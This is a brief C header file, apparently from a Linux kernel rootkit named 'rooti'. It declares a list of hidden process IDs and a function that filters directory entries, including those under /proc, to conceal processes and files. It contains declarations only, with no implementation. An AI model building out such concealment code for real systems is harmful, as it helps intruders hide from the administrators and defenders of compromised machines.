#ifndef _ROOTI_HIDING_DENTRY_H
#define _ROOTI_HIDING_DENTRY_H

#include <linux/types.h>
#include <linux/dirent.h>
#include <linux/list.h>

extern struct list_head rooti_hidden_pids;

size_t rooti_hide_dir_entries(struct linux_dirent64 *user_buf, size_t count, bool is_proc_dir);

#endif
